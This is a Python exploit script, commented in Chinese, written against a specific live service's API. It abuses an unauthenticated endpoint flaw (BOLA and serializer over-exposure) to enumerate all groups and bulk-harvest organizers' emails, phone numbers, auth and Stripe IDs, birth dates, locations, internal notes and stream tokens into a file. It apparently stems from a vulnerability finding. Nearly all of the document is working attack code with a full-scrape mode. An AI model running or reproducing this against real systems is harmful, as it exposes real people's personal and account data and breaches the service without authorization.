#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Hank / apollo.gethank.com —— GET /groups/{group_id}/experiences 未授权
返回 group_experience 内嵌的 organizer 完整(admin)用户对象（email/phone/
auth0_id/stripe_id/dob/zipcode/lat/long/internal_notes/stream_token）。

finding: task#31 / 1298 (unauthorized / sensitive-data-exposure, BOLA + serializer over-exposure)

前置：HTTPS 可达 apollo.gethank.com，无需 Cookie / Token / 账号。
用法：
  python apollo_groups_experiences_organizer_leak.py --group-id <uuid> --pages 1
  python apollo_groups_experiences_organizer_leak.py --full --out organizers.jsonl
"""

import argparse
import json
import sys
import time
import urllib.request

BASE = "https://apollo.gethank.com"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

# 强制直连：忽略环境变量里的 HTTP(S)_PROXY / TUN，避免结论被代理污染
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))

# organizer 上属于「完整(admin)序列化器」才有的字段
SENSITIVE = ("email", "phone", "auth0_id", "stripe_id", "dob", "zipcode",
             "lat", "long", "internal_notes", "stream_token", "admin")


def jget(path, timeout=30):
    req = urllib.request.Request(
        BASE + path, headers={"User-Agent": UA, "Accept": "application/json"})
    with OPENER.open(req, timeout=timeout) as r:
        return r.status, json.loads(r.read().decode("utf-8", "replace"))


def list_groups(page=1, per_page=10):
    return jget("/groups?page=%d&per_page=%d" % (page, per_page))


def group_experiences(gid, page=1, limit=50):
    return jget("/groups/%s/experiences?limit=%d&page=%d" % (gid, limit, page))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--group-id", help="只打这一组（先做单点确认）")
    ap.add_argument("--pages", type=int, default=1, help="每组翻几页（非 --full 时生效）")
    ap.add_argument("--full", action="store_true", help="翻完全部组与全部页")
    ap.add_argument("--limit", type=int, default=50, help="服务端上限 50")
    ap.add_argument("--out", default="organizers.jsonl")
    ap.add_argument("--delay", type=float, default=0.5)
    args = ap.parse_args()

    # 步骤 0：基线 —— 证明 /groups 匿名可读且能枚举 group id
    st, data = list_groups(1, 10)
    if st != 200 or "results" not in data:
        sys.exit("[-] /groups 基线失败 HTTP %s: %s\n"
                 "    常见原因：被本地代理/TUN 改写、目标已加鉴权" % (st, str(data)[:200]))

    total_groups = data.get("metadata", {}).get("total_count", 0)
    gids = [g["id"] for g in data["results"]]

    if args.group_id:
        gids = [args.group_id]
    elif args.full:
        page = 2
        while len(gids) < total_groups:
            st, data = list_groups(page, 10)
            if st != 200 or not data.get("results"):
                break
            gids += [g["id"] for g in data["results"]]
            page += 1
            time.sleep(args.delay)

    print("[+] 组 id 匿名可枚举：total_count=%s，本次处理 %d 组" % (total_groups, len(gids)))

    seen, out = set(), open(args.out, "w", encoding="utf-8")
    for i, gid in enumerate(gids, 1):
        try:
            st, d = group_experiences(gid, 1, args.limit)
        except Exception as e:
            print("[-] %s: %s" % (gid, e))
            continue
        if st != 200:
            print("[-] %s -> HTTP %s" % (gid, st))
            continue

        meta = d.get("metadata", {})
        pages = args.pages
        if args.full:
            total = int(meta.get("total_count", 0) or 0)
            pages = max(1, -(-total // args.limit))

        for p in range(1, pages + 1):
            if p > 1:
                try:
                    st, d = group_experiences(gid, p, args.limit)
                except Exception:
                    break
                if st != 200:
                    break
            for row in d.get("results") or []:
                exp = row.get("experience") or {}
                org = exp.get("organizer") or {}
                uid = org.get("id")
                if not uid or uid in seen:
                    continue
                seen.add(uid)
                rec = {"group_id": gid, "experience_id": exp.get("id")}
                rec.update({k: org.get(k) for k in SENSITIVE if k in org})
                out.write(json.dumps(rec, ensure_ascii=False) + "\n")
            time.sleep(args.delay)

        if i % 10 == 0:
            print("[+] %d/%d 组，累计 organizer %d" % (i, len(gids), len(seen)))

    out.close()
    print("[+] done：%d 个唯一 organizer -> %s" % (len(seen), args.out))
    print("[i] 判据：organizer 出现 email/phone/auth0_id/stripe_id/dob/stream_token 任一即命中；"
          "对照 GET /experiences/{id} 的 organizer 只有 public 字段。")


if __name__ == "__main__":
    main()